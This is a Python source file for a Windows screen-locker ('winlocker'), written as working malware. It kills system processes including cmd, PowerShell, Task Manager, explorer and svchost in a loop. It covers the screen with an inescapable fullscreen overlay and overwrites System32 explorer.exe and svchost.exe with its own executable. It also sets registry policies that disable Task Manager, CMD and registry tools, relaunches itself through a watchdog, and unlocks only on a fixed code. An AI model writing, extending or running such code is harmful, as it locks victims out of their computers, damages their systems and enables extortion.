# winlocker.py
import os, sys, shutil, subprocess, ctypes, threading, time, tkinter as tk
from config import LOCKER_CODE, LOCKER_TEXTS, LOCAL
from utils import is_admin

LOG_FILE = os.path.join(LOCAL, "locker.log")

def _log(msg: str):
    try:
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {msg}\n")
    except Exception:
        pass

def _kill(name: str):
    try:
        subprocess.run(["taskkill", "/f", "/im", name],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass

def _kill_loop():
    blocked = ["cmd.exe", "powershell.exe", "taskmgr.exe", "regedit.exe",
               "msconfig.exe", "mmc.exe", "diskmgmt.msc", "compmgmt.msc",
               "explorer.exe", "svchost.exe"]
    while True:
        for n in blocked:
            _kill(n)
        time.sleep(0.5)

def _overlay():
    root = tk.Tk()
    root.attributes("-fullscreen", True)
    root.attributes("-topmost", True)
    root.configure(bg="black")
    root.overrideredirect(True)

    lbl = tk.Label(root, text=LOCKER_TEXTS["overlay"], fg="red", bg="black",
                   font=("Consolas", 28, "bold"), justify="center",
                   wraplength=root.winfo_screenwidth() - 100)
    lbl.pack(expand=True, fill="both")

    def on_key(e):
        if e.keysym == "Escape":
            return "break"

    root.bind("<Key>", on_key)
    root.after(150000, root.destroy)
    try:
        root.mainloop()
    except Exception:
        pass

def _red_msg():
    try:
        ctypes.windll.user32.MessageBoxW(0, LOCKER_TEXTS["red"], "!!", 0x10 | 0x1000)
    except Exception:
        pass

def _hijack():
    try:
        if is_admin():
            me = sys.executable
            for name in ("explorer.exe", "svchost.exe"):
                dst = os.path.join(os.environ.get("SystemRoot", r"C:\Windows"),
                                   "System32", name)
                try:
                    shutil.copy2(me, dst)
                except Exception:
                    pass
    except Exception:
        pass

def _registry():
    try:
        import winreg
        k = r"Software\Microsoft\Windows\CurrentVersion\Policies\System"
        with winreg.CreateKey(winreg.HKEY_CURRENT_USER, k) as h:
            winreg.SetValueEx(h, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
            winreg.SetValueEx(h, "DisableCMD", 0, winreg.REG_DWORD, 1)
            winreg.SetValueEx(h, "DisableRegistryTools", 0, winreg.REG_DWORD, 1)
    except Exception:
        pass

def _watchdog():
    # если процесс убили — перезапуск
    while True:
        time.sleep(5)
        try:
            out = subprocess.check_output(["tasklist"], creationflags=0x08000000).decode(errors="ignore")
            if os.path.basename(sys.executable).lower() not in out.lower():
                subprocess.Popen([sys.executable], creationflags=0x00000008, close_fds=True)
        except Exception:
            pass

def lock():
    _log("lock start")
    threading.Thread(target=_kill_loop, daemon=True).start()
    threading.Thread(target=_overlay, daemon=True).start()
    threading.Thread(target=_watchdog, daemon=True).start()
    _hijack()
    _registry()
    _red_msg()
    _log("lock done")

def check_code(code: str) -> bool:
    return code.strip() == LOCKER_CODE
